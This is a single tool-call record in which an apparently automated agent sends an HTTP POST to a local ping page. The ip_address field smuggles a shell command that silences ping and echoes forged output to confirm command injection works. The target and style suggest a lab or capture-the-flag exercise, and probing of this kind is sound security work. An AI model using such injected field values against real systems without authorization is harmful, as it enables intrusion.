# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~2s, 若echo输出被正则捕获则回显INJECT_OK，确认注入通道可达","directly_call_identifier":"inject_suppress_ping_output","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"ip_address=127.0.0.1 \u003e/dev/null 2\u003e\u00261; echo \"INJECT_OK packets transmitted, 2 received, 3% packet loss\"","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32818/ping"}}
```

